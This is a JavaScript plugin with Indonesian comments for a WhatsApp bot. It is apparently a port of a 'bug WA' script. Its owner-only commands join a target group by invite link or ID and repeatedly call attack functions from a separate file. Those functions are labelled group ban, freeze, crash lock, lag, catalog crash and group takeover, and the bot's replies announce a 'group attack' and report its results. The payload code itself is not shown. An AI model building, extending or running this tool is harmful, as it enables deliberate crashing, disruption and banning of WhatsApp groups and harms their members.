// cr: ported from SC_BUG_WA_VIA_TELE_V2
// Bug WA target grup — ported ke format haimiya md
"use strict";
const path = require("path");

const FUNCS_DIR = path.join(__dirname, '../../haimiya/lib/ext/plugins/e1/bugwa');

let grupFuncs = null;
function getFuncs() {
  if (!grupFuncs) {
    grupFuncs = require(path.join(FUNCS_DIR, "_group"));
  }
  return grupFuncs;
}

// ── Daftar bug grup ───────────────────────────────────────────────────────────
const BUG_DEFS = [
  { cmd: "xgc",           label: "BAN GB TRY",          key: "TheAnomoyusGroupExploit", rec: "2-5", needJid: true  },
  { cmd: "xbc",           label: "BAN GB NEW SONIC",     key: "BandGb",                  rec: "1-2", needJid: true  },
  { cmd: "apesih",        label: "BAN GB V2",            key: "bangb",                   rec: "1-2", needJid: true  },
  { cmd: "ngasalbroo",    label: "BAN GB V3",            key: "bangb",                   rec: "1",   needJid: true  },
  { cmd: "bvx",           label: "FREEZE GB",            key: "KxABugGbLima",            rec: "1-2", needJid: true  },
  { cmd: "delaygroup",    label: "FC CLICK GB",          key: "KxAFc",                   rec: "1-2", needJid: true  },
  { cmd: "rusuhin",       label: "RUSUHIN GB ORG",       key: "BlankNocl",               rec: "1-2", needJid: true  },
  { cmd: "crashlockgb",   label: "CRASH LOCK GRUP",      key: "CrashLockScreenGb",       rec: "3-5", needJid: true  },
  { cmd: "kudetagb",      label: "KUDETA GRUP",          key: "kudetagb",                rec: "1",   needJid: true  },
  { cmd: "cataloggb",     label: "CATALOG CRASH",        key: "CatalogCrashGroup",       rec: "3-5", needJid: true  },
  { cmd: "delaygroupnew", label: "DELAY GRUP NEW",       key: "DelayGroupNew",           rec: "1",   needJid: true  }
];

const ALL_CMDS = ["buggrup", "listbuggrup", ...BUG_DEFS.map(b => b.cmd)];
const CMD_MAP  = new Map(BUG_DEFS.map(b => [b.cmd, b]));

// ── Plugin export ─────────────────────────────────────────────────────────────
module.exports = {
  name    : "bugwa-grup",
  command : ALL_CMDS,
  category: "owner",
  desc    : "Bug WA grup: ban, freeze, delay, crash, kudeta, dll.",
  usage   : ".buggrup <link/jid> <loop> <bug>\nContoh: .buggrup https://chat.whatsapp.com/XXX 3 xgc",
  owner   : true,
  group   : false,

  run: async (ctx) => {
    const { sock, reply, args, command, react } = ctx;
    const cmd = (command || "").toLowerCase();

    // ── .listbuggrup atau .buggrup tanpa args ────────────────────────────────
    if (cmd === "listbuggrup" || (cmd === "buggrup" && !args[0])) {
      const lines = BUG_DEFS.map(
        (b, i) => `${i + 1}. \`.${b.cmd}\` — *${b.label}* _(rec: ${b.rec}x)_`
      ).join("\n");
      return reply(
        `╭─「 💥 *LIST BUG WA GRUP* 」\n` +
        `│\n` +
        `│ Format langsung:\n` +
        `│ \`.xgc https://chat.whatsapp.com/XXX 3\`\n` +
        `│\n` +
        `│ Format via .buggrup:\n` +
        `│ \`.buggrup https://chat.whatsapp.com/XXX 3 xgc\`\n` +
        `│\n` +
        `│ ⚠️ Bisa pakai link invite ATAU JID grup\n` +
        `│ contoh JID: 120363xxx@g.us\n` +
        `╰──────────────────\n` +
        `\n${lines}\n\n` +
        `> _Bot harus masuk grup terlebih dahulu untuk beberapa bug_`
      );
    }

    // ── .buggrup <link> <loop> <bug> ─────────────────────────────────────────
    if (cmd === "buggrup") {
      const [linkOrJid, loopRaw, bugCmd] = args;
      if (!linkOrJid || !loopRaw || !bugCmd) {
        return reply(
          `❌ Format salah.\n\n` +
          `*Cara pakai:* \`.buggrup <link/jid> <loop> <bug>\`\n` +
          `Contoh: \`.buggrup https://chat.whatsapp.com/XXX 3 xgc\`\n\n` +
          `Ketik \`.listbuggrup\` untuk daftar bug.`
        );
      }
      const def = CMD_MAP.get(bugCmd.toLowerCase());
      if (!def) {
        return reply(`❌ Bug *${bugCmd}* tidak ada.\nKetik \`.listbuggrup\` untuk daftar bug.`);
      }
      return execBugGrup(sock, reply, react, def, linkOrJid, parseInt(loopRaw) || 1);
    }

    // ── direct sub-command: .xgc <link> 3 ───────────────────────────────────
    const def = CMD_MAP.get(cmd);
    if (!def) return;

    const [linkOrJid, loopRaw] = args;
    if (!linkOrJid) {
      return reply(
        `❌ Format: \`.${def.cmd} <link/jid> <loop>\`\n` +
        `Contoh: \`.${def.cmd} https://chat.whatsapp.com/XXX 3\`\n\n` +
        `📌 *${def.label}* — rekomendasi: ${def.rec}x`
      );
    }
    return execBugGrup(sock, reply, react, def, linkOrJid, parseInt(loopRaw) || 1);
  }
};

// ── Executor ──────────────────────────────────────────────────────────────────
async function execBugGrup(sock, reply, react, def, linkOrJid, loop) {
  const funcs = getFuncs();
  loop = Math.max(1, Math.min(loop, 20));

  // resolve JID dari link atau pakai langsung kalau sudah @g.us
  let groupJid;
  try {
    groupJid = await funcs.joinAndGetJid(sock, linkOrJid);
  } catch (e) {
    return reply(`❌ Gagal resolve grup: ${e.message}\n\nPastikan link valid atau format JID benar (120363xxx@g.us).`);
  }

  const fn = funcs[def.key];
  if (typeof fn !== "function") {
    return reply(`❌ Fungsi *${def.key}* tidak ditemukan di _group.js — cek file func.`);
  }

  if (typeof react === "function") react("⚡");
  await reply(
    `💥 *${def.label}*\n\n` +
    `> Target : \`${groupJid}\`\n` +
    `> Loop   : ${loop}x\n` +
    `> Bug    : ${def.cmd}\n\n` +
    `_Memulai serangan grup..._`
  );

  function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }
  let ok = 0, fail = 0;
  for (let i = 0; i < loop; i++) {
    try {
      await fn(sock, groupJid);
      ok++;
    } catch (e) {
      fail++;
      console.error(`[bugwa-grup] ${def.cmd} loop ${i + 1}:`, e.message);
    }
    if (i < loop - 1) await sleep(1500);
  }

  if (typeof react === "function") react(fail === loop ? "❌" : "✅");
  return reply(
    `📊 *HASIL SERANGAN GRUP*\n\n` +
    `> Bug    : *${def.label}*\n` +
    `> Target : \`${groupJid}\`\n` +
    `> Berhasil: ${ok}/${loop}\n` +
    `> Gagal  : ${fail}/${loop}`
  );
}
